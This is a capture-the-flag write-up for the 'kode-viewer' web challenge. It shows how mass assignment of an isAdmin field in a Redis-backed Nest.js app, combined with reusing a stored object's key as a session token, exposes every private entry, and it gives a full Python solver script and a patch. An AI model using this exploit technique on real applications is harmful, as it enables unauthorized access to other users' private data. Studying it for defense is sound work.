---
title: kode-viewer
description: Injecting an isAdmin key into a Redis-backed Nest.js app and using the stored kode's ID as a session token to read private kode.
icon: Globe
tags: [auth-bypass, redis]
---

### Description

Elevate your kode-share experience with kode-viewer.

by vidner

***

### Analysis

We are given the full source code of a website built using Nest.js. From the `docker-compose.yml` we can infer that the database used for this challenge is Redis.

```yaml
services:
  kode-viewer:
    build:
      context: .
      args:
        - PASSWORD=root
    ports:
      - '10000:3000'
    depends_on:
      - redis
    environment:
      - REDIS_HOST=redis
      - REDIS_PORT=6379
  redis:
    image: public.ecr.aws/docker/library/redis:alpine
    volumes:
      - ./redis-data:/data
```

From the `kode.services.ts` file, we could see that the `create` function uses the whole `payload` argument and expands it when sending it to the Redis database. This is dangerous since we can add new keys outside of the `KodeDTO` type. The `payload` is not checked against the `KodeDTO` type since types are only a suggestion in TypeScript, rather than a strict rule.

```typescript
// snip
  async create(email: string, payload: KodeDTO) {
    payload.kind = payload.kind ? 'private' : 'public';
    const key = `kode-${email}-${payload.name}-${payload.lang}-${payload.kind}`;
    return this.kv.set(key, { email, ...payload }, 1200);
  }
// snip
```

In the `list` function, we can see that we could only see our own kode if we are not an admin. But if we are an admin, we can see every kode in the database. So we would probably want to be an admin to get the flag.

```typescript
// snip
async list(user: Session) {
    const kodes = user.isAdmin
      ? await this.kv.find('kode-*')
      : await this.kv.find(`kode-${user.email}-*`);
    return this.parse(kodes);
  }
// snip
```

### Solution

To somehow overwrite the user, we need to look at how the session is implemented. The session token is just a random UUIDv4 and no sanitisation is applied to it.

```typescript
// snip
    const sessionId = uuidv4();
    await this.kv.set(sessionId, user, 1800);
// snip
```

Therefore, we can use a kode ID as a session token, where that kode is injected with an `isAdmin` with a value of `True`. This exploit is possible because of Redis, which does not have a concept of tables. This means that if different types of objects are using the same database, the key must be identifiable to that type and also checked rigorously to avoid collisions like what is happening in this case.

```python
r = requests.post(f"http://{ip}:{port}/kode",
                  data={
                     "name": "asdf", 
                     "lang": "python", 
                     "kode": "hello", 
                     "isAdmin": True
                  },
                  headers={"Cookie": f"session={session}"},
                  allow_redirects=False
)
```

Then, the new kode can be interpreted as a session token and we can get all the kode in the database. On the remote service, the kode containing the flag will start with `flag` as the name and will be set to private.

### Solver Script

```python
#!/usr/bin/env python3
import requests
import sys
import re

ip = sys.argv[1]
port = "10000"

EMAIL = "a@aa.com"
PASSWORD = "dasdnnsaldnsa"
PAYLOAD = "kode-a@aa.com-asdf-python-public"

r = requests.post(f"http://{ip}:{port}/auth/register", 
                  data={"email": EMAIL, "password": PASSWORD},
)

r = requests.post(f"http://{ip}:{port}/auth/login", 
                  data={"email": EMAIL, "password": PASSWORD},
                  allow_redirects=False
)

session = r.cookies["session"]
r = requests.post(f"http://{ip}:{port}/kode",
                  data={
                     "name": 
                     "asdf", 
                     "lang": "python", 
                     "kode": "hello", 
                     "isAdmin": True
                  },
                  headers={"Cookie": f"session={session}"},
                  allow_redirects=False
)

session = PAYLOAD
r = requests.get(
    f"http://{ip}:{port}/kode", 
    headers={"Cookie": f"session={session}"}
)

flags = r.text
flag_urls = re.findall(r"\".*flag_.*-private\"", flags)

for flag_url in flag_urls:
    flag_url = flag_url.replace("\"", "")
    r = requests.get(
        f"http://{ip}:{port}{flag_url}", 
        headers={"Cookie": f"session={session}"}
     )
    print(r.text, flush=True)
```

### Patch

Since the culprit is the `create` function, we can patch it to only insert the keys that are defined by `KodeDTO`.

```typescript
// snip
  async create(email: string, payload: KodeDTO) {
    payload.kind = payload.kind ? 'private' : 'public';
    const key = `kode-${email}-${payload.name}-${payload.lang}-${payload.kind}`;
    return this.kv.set(key, { email, kind: payload.kind, name: payload.name, lang: payload.lang, kode: payload.kode }, 1200);
  }
// snip
```

But after the competition, we realised that there were exploits other than ours. So the true patch is to not use Redis as your main database xD.
